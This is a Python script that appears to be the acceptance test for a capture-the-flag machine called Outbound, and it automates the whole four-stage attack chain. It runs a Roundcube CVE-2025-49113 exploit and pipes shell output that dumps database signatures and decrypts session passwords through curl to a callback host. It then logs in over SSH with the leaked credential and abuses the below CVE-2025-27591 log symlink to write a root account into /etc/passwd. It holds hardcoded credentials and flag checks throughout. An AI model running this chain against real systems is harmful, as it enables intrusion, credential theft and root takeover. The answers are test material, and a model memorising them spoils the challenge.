#!/usr/bin/env python3
"""Player-side Outbound chain acceptance; flags are never read with docker exec."""

from __future__ import annotations

import argparse
import base64
import json
import os
import re
import shlex
import subprocess
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from business import read_jacob_mailbox

FLAG_RE = re.compile(r"TTP\{[a-z2-7]{16}\}")


class CallbackHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        payload = self.rfile.read(length)
        key = self.path.strip("/").split("?", 1)[0]
        self.server.received[key] = payload
        event = self.server.events.get(key)
        if event:
            event.set()
        self.send_response(204)
        self.end_headers()

    def log_message(self, _format, *_args):
        return


def shell_script(script: str) -> str:
    encoded = base64.b64encode(script.encode()).decode()
    return f"printf %s {shlex.quote(encoded)} | base64 -d | sh"


def run_poc(poc: str, base_url: str, command: str) -> None:
    result = subprocess.run(
        ["php", poc, base_url, "tyler", "LhKL1o9Nm3X2", command],
        capture_output=True,
        text=True,
        timeout=90,
    )
    if result.returncode != 0:
        raise RuntimeError("CVE-2025-49113 player-side exploit failed:\n" + result.stdout + result.stderr)


def ssh_command(port: int, password: str, command: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        [
            "sshpass", "-p", password, "ssh",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=10",
            "-p", str(port),
            "jacob@127.0.0.1",
            command,
        ],
        capture_output=True,
        text=True,
        timeout=30,
    )


def require(condition: bool, message: str) -> None:
    if not condition:
        raise RuntimeError(message)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", required=True)
    parser.add_argument("--poc", required=True)
    parser.add_argument("--callback-port", type=int, default=18081)
    parser.add_argument("--ssh-port", type=int, default=12222)
    parser.add_argument("--through", choices=("web", "mail", "user", "root"), default="root")
    args = parser.parse_args()

    release_path = Path(__file__).resolve().parents[1] / "flags" / "releases" / "0.1.0.json"
    expected = json.loads(release_path.read_text(encoding="utf-8"))["flags"]

    server = ThreadingHTTPServer(("0.0.0.0", args.callback_port), CallbackHandler)
    server.received = {}
    server.events = {key: threading.Event() for key in ("web", "session")}
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    callback = f"http://host.docker.internal:{args.callback_port}"
    try:
        web_php = r'''$db=new PDO("mysql:host=localhost;dbname=roundcube","roundcube","RCDBPass2025");$q=$db->query("SELECT i.signature FROM identities i JOIN users u ON u.user_id=i.user_id WHERE u.username='jacob' AND i.standard=1 AND i.del=0 LIMIT 1");echo $q->fetchColumn();'''
        web_script = (
            "{ id -u; php -r " + shlex.quote(web_php) + "; }"
            + f" | curl -fsS --data-binary @- {callback}/web"
        )
        run_poc(args.poc, args.base_url, shell_script(web_script))
        require(server.events["web"].wait(20), "Web Flag callback was not received")
        web_output = server.received["web"].decode(errors="replace")
        require(web_output.startswith("33\n"), "Roundcube code execution did not run as www-data")
        web_flag = FLAG_RE.search(web_output)
        require(web_flag is not None and web_flag.group(0) == expected["web"], "Web Flag did not match Jacob's released identity signature")
        print("Outbound Roundcube CVE-2025-49113 Web stage: PASS")
        if args.through == "web":
            print("Outbound Webmail Challenge completed from a clean target: PASS")
            return 0

        php_code = r'''$db=new PDO("mysql:host=localhost;dbname=roundcube","roundcube","RCDBPass2025");foreach($db->query("SELECT vars FROM session") as $row){$raw=base64_decode($row[0]);if(strpos($raw,'username|s:5:"jacob"')!==false && preg_match('/password\|s:32:"([^"]+)"/',$raw,$m)){passthru("/var/www/roundcube/bin/decrypt.sh ".escapeshellarg($m[1]));break;}}'''
        session_script = (
            "php -r " + shlex.quote(php_code)
            + f" | curl -fsS --data-binary @- {callback}/session"
        )
        run_poc(args.poc, args.base_url, shell_script(session_script))
        require(server.events["session"].wait(20), "Decrypted Jacob mailbox password callback was not received")
        mailbox_password = server.received["session"].decode(errors="replace").strip()
        require(8 <= len(mailbox_password) <= 64, "Decrypted Jacob mailbox password has an unexpected format")
        print("Outbound Roundcube Session password recovery: PASS")

        messages = read_jacob_mailbox(args.base_url, mailbox_password)
        mail_flag = FLAG_RE.search(messages["mail"])
        require(mail_flag is not None and mail_flag.group(0) == expected["mail"], "Jacob mailbox Flag did not match the released email value")
        if args.through == "mail":
            print("Outbound Mailbox Challenge completed from a clean target: PASS")
            return 0
        ssh_match = re.search(r"credentials to log into your account:\s*([A-Za-z0-9_-]+)", messages["ssh"], re.IGNORECASE)
        require(ssh_match is not None, "Jacob's mailbox did not disclose the separate SSH credential")
        ssh_password = ssh_match.group(1)
        print("Outbound Jacob Roundcube mailbox and mail Flag: PASS")

        user_result = ssh_command(args.ssh_port, ssh_password, "id -un; cat /home/jacob/user.txt")
        require(user_result.returncode == 0 and "jacob" in user_result.stdout.splitlines(), "SSH login as Jacob failed")
        user_flag = FLAG_RE.search(user_result.stdout)
        require(user_flag is not None and user_flag.group(0) == expected["user"], "SSH User Flag did not match the released file value")
        negative = ssh_command(args.ssh_port, ssh_password, "cat /root/root.txt")
        require(negative.returncode != 0, "Jacob unexpectedly read the root-only Flag")
        print("Outbound OpenSSH User stage: PASS")
        if args.through == "user":
            print("Outbound SSH Challenge completed from a clean target: PASS")
            return 0

        first = ssh_command(
            args.ssh_port,
            ssh_password,
            "timeout 3 sudo /usr/bin/below >/tmp/below-first.log 2>&1 || true; "
            "test -d /var/log/below && stat -c '%a' /var/log/below; "
            "test -f /var/log/below/error_root.log && stat -c '%a' /var/log/below/error_root.log",
        )
        require(first.returncode == 0 and "777" in first.stdout and "666" in first.stdout, "below did not create the original world-writable log boundary")

        second = ssh_command(
            args.ssh_port,
            ssh_password,
            "rm -f /var/log/below/error_root.log && "
            "ln -s /etc/passwd /var/log/below/error_root.log && "
            "timeout 3 sudo /usr/bin/below >/tmp/below-second.log 2>&1 || true; "
            "mode=$(stat -c %a /etc/passwd); test \"$mode\" = 666 && "
            "printf '%s\\n' 'bilal:$1$9thadEOP$46yLKP/db/DuNgdNSzSzU0:0:0:root:/root:/bin/bash' >> /etc/passwd && "
            "printf '%s\\n' bilal | su - bilal -c 'cat /root/root.txt'",
        )
        require(second.returncode == 0, "below log symlink did not grant the expected file permission boundary: " + second.stderr)
        root_flag = FLAG_RE.search(second.stdout)
        require(root_flag is not None and root_flag.group(0) == expected["root"], "Root Flag did not match the released root-only file")
        print("Outbound below CVE-2025-27591 Root stage: PASS")
        print("Outbound four-stage player-side attack chain: PASS")
    finally:
        server.shutdown()
        server.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
